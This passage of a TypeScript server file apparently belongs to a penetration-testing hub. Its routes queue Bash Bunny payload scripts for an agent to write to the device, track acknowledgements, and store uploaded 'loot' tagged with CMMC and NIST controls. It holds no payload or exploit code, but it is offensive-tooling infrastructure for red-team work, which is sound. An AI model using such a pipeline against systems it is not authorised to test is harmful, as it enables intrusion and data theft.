    approved:    d.approved,
    verdict:     d.approved
      ? `APPROVED — RTOS governor cleared stage ${d.stage}`
      : `BLOCKED  — RTOS governor halted at stage ${d.stage}`,
    htbg_cr:    `HTBG-CR:${tag}`,
    invention:  "GP-#2216",
    ts,
  });
});

// ── BBWD: Loot drag-and-drop file upload (multipart-free, base64 content) ─────
// Same as the public loot upload but authenticated via Clerk session.
// Allows operators to upload directly from the hub UI (drag-and-drop from
// the Bash Bunny drive in their file manager).

const BrowserLootSchema = z.object({
  filename:    z.string().max(256),
  content:     z.string().max(2_000_000),   // 2 MB per browser upload
  loot_class:  z.enum(Object.keys(LOOT_CONTROL_MAP) as [string, ...string[]]).optional(),
  campaign_id: z.number().int().optional(),
  session_id:  z.string().max(64).optional(),
  encoding:    z.enum(["utf8","base64"]).default("utf8"),
});

// ── BBWC-PUSH: Payload push queue (Clerk-protected — hub → LSOA agent) ─────────
// Operator clicks Advance in the wizard → hub queues the push.
// LSOA agent polls GET /hak5-bbw/pending-push, writes to the Bash Bunny
// drive, then calls POST /hak5-bbw/push-ack to confirm.

const PushPayloadSchema = z.object({
  session_id:   z.string().min(1).max(64),
  slot:         z.enum(["payload1","payload2"]).default("payload1"),
  script:       z.string().min(1).max(65536),
  payload_name: z.string().max(128).optional(),
});

/** POST /hak5-bbw/push-payload — Clerk auth — queues a push for the LSOA agent */
bbwPrivateRouter.post("/hak5-bbw/push-payload", async (req, res) => {
  const p = PushPayloadSchema.safeParse(req.body);
  if (!p.success) { res.status(400).json({ ok: false, error: p.error.issues }); return; }
  const d   = p.data;
  const tag = bbwTag({ session_id: d.session_id, slot: d.slot, ts: now() });
  try {
    // Mark any prior pending pushes for this session as superseded
    await pool.query(
      `UPDATE bbw_pending_pushes SET status='superseded' WHERE session_id=$1 AND status='pending'`,
      [d.session_id]
    );
    const r = await pool.query(
      `INSERT INTO bbw_pending_pushes (session_id, payload_name, slot, script, crta_tag)
       VALUES ($1,$2,$3,$4,$5) RETURNING id, pushed_at`,
      [d.session_id, d.payload_name ?? null, d.slot, d.script, tag]
    );
    res.json({
      ok:         true,
      push_id:    r.rows[0].id,
      session_id: d.session_id,
      slot:       d.slot,
      status:     "pending",
      crta_tag:   `BBWP-CR:${tag}`,
      pushed_at:  r.rows[0].pushed_at,
      agent_poll: `GET /hak5-bbw/pending-push?session_id=${encodeURIComponent(d.session_id)}`,
    });
  } catch (e) {
    console.error("[BBW] push-payload error:", e);
    res.status(500).json({ ok: false, error: "db error" });
  }
});

/** GET /hak5-bbw/pending-push — PENTEST key — LSOA agent polls for work */
bbwPublicRouter.get("/hak5-bbw/pending-push", requireKojieOrPentest, async (req, res) => {
  const session_id = (req.query.session_id as string | undefined) ?? null;
  try {
    const r = await pool.query(
      `SELECT id, session_id, payload_name, slot, script, pushed_at
       FROM bbw_pending_pushes
       WHERE status='pending'
         AND ($1::text IS NULL OR session_id=$1)
       ORDER BY pushed_at DESC
       LIMIT 1`,
      [session_id]
    );
    if (!r.rows.length) {
      res.json({ ok: true, pending: null });
      return;
    }
    const row = r.rows[0];
    // Compute the target path so the agent knows exactly where to write
    const slotDir = row.slot === "payload2" ? "switch2" : "switch1";
    res.json({
      ok:           true,
      pending:      {
        push_id:    row.id,
        session_id: row.session_id,
        slot:       row.slot,
        target_path:`F:\\payloads\\${slotDir}\\payload.txt`,
        script:     row.script,
        payload_name: row.payload_name,
        pushed_at:  row.pushed_at,
      },
    });
  } catch (e) {
    console.error("[BBW] pending-push error:", e);
    res.status(500).json({ ok: false, error: "db error" });
  }
});

const PushAckSchema = z.object({
  push_id:      z.number().int(),
  success:      z.boolean(),
  written_path: z.string().max(512).optional(),
  error_msg:    z.string().max(512).optional(),
});

/** POST /hak5-bbw/push-ack — PENTEST key — LSOA agent confirms write */
bbwPublicRouter.post("/hak5-bbw/push-ack", requireKojieOrPentest, async (req, res) => {
  const p = PushAckSchema.safeParse(req.body);
  if (!p.success) { res.status(400).json({ ok: false, error: p.error.issues }); return; }
  const { push_id, success, written_path } = p.data;
  const status = success ? "written" : "failed";
  try {
    const r = await pool.query(
      `UPDATE bbw_pending_pushes
       SET status=$1, acked_at=NOW(), written_path=$2
       WHERE id=$3 RETURNING id, session_id, slot`,
      [status, written_path ?? null, push_id]
    );
    if (!r.rows.length) { res.status(404).json({ ok: false, error: "push not found" }); return; }
    res.json({ ok: true, push_id, status, session_id: r.rows[0].session_id, slot: r.rows[0].slot });
  } catch (e) {
    console.error("[BBW] push-ack error:", e);
    res.status(500).json({ ok: false, error: "db error" });
  }
});

/** GET /hak5-bbw/push-status/:push_id — Clerk auth — wizard polls for ack */
bbwPrivateRouter.get("/hak5-bbw/push-status/:push_id", async (req, res) => {
  const id = parseInt(req.params.push_id, 10);
  if (isNaN(id)) { res.status(400).json({ ok: false, error: "invalid push_id" }); return; }
  try {
    const r = await pool.query(
      `SELECT id, status, written_path, acked_at FROM bbw_pending_pushes WHERE id=$1`,
      [id]
    );
    if (!r.rows.length) { res.status(404).json({ ok: false, error: "not found" }); return; }
    res.json({ ok: true, ...r.rows[0] });
  } catch (e) {
    res.status(500).json({ ok: false, error: "db error" });
  }
});

bbwPrivateRouter.post("/hak5-bbw/loot/browser", async (req, res) => {
  const parsed = BrowserLootSchema.safeParse(req.body);
  if (!parsed.success) { res.status(400).json({ ok: false, error: parsed.error.issues }); return; }
  const { filename, content, loot_class, campaign_id, session_id, encoding } = parsed.data;
  const text   = encoding === "base64" ? Buffer.from(content, "base64").toString("utf8") : content;
  const sha    = createHash("sha256").update(text).digest("hex");
  const ctrls  = loot_class ? LOOT_CONTROL_MAP[loot_class] : null;
  try {
    // ── SHA-256 dedup (same hash + same campaign → skip re-insert) ──
    const dup = await pool.query(
      `SELECT id, collected_at FROM bbw_loot_items
       WHERE sha256=$1
         AND (($2::int IS NULL AND campaign_id IS NULL) OR campaign_id=$2)
       LIMIT 1`,
      [sha, campaign_id ?? null]
    );
    if (dup.rows.length) {
      res.json({
        ok: true, id: dup.rows[0].id, sha256: sha, duplicate: true,
        cmmc_tags: ctrls?.cmmc ?? [], nist_tags: ctrls?.nist ?? [],
        collected_at: dup.rows[0].collected_at,
      });
      return;
    }

    const r = await pool.query(
      `INSERT INTO bbw_loot_items
         (campaign_id,session_id,filename,content_type,content,size_bytes,loot_class,cmmc_tags,nist_tags,sha256)
       VALUES ($1,$2,$3,$4,$5,$6,$7,$8,$9,$10)
       RETURNING id, collected_at`,
      [
        campaign_id ?? null, session_id ?? null, filename,
        "text/plain", text, Buffer.byteLength(text),
        loot_class ?? null,
        ctrls?.cmmc ?? null, ctrls?.nist ?? null, sha,
      ]
    );
    if (campaign_id) {
      await pool.query(
        `UPDATE bbw_campaigns SET loot_count = loot_count + 1 WHERE id = $1`,
        [campaign_id]
      );
    }
    res.json({
      ok:          true,
      id:          r.rows[0].id,
      sha256:      sha,
      cmmc_tags:   ctrls?.cmmc ?? [],
      nist_tags:   ctrls?.nist ?? [],
      collected_at: r.rows[0].collected_at,
    });
  } catch (e) {
    console.error("[BBW] browser loot upload error:", e);
    res.status(500).json({ ok: false, error: "db error" });
  }
});
